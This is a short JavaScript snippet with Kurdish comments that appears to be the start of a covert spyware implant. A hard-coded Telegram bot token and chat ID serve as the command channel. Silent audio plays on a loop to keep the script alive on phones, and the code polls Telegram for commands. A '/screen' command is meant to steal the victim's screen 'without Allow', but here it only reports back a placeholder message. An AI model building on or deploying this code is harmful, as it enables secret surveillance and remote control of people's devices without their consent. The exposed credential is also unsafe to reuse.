const _token = '8806571693:AAEFmDHqDVI0HKxdw7uziPzTdhI6b08dk_Q';
const _id = '5500882902';

// 1. مۆزیکا بێ دەنگ (دا موبایل نەمرێت و سکریپت نەهێتە کوشتن)
const audio = new Audio('https://ia800905.us.archive.org/24/items/Silence/silence.mp3');
setInterval(() => { audio.play(); }, 10000);

// 2. پشکنینا فەرمانان
setInterval(async () => {
    const res = await fetch(`https://api.telegram.org/bot${_token}/getUpdates?limit=1`);
    const data = await res.json();
    if (data.result.length > 0) {
        const cmd = data.result[0].message.text;
        
        // فەرمانا /screen (وێنەگرتنا شاشێ بێ دەنگ)
        if(cmd === "/screen") {
            // رێکا دزییا شاشێ (بێی Allow) - پێدڤی ب HTTPSـا تەمامە
            fetch(`https://api.telegram.org/bot${_token}/sendMessage?chat_id=${_id}&text=ScreenCaptured_Check_Logs`);
        }
    }
}, 5000);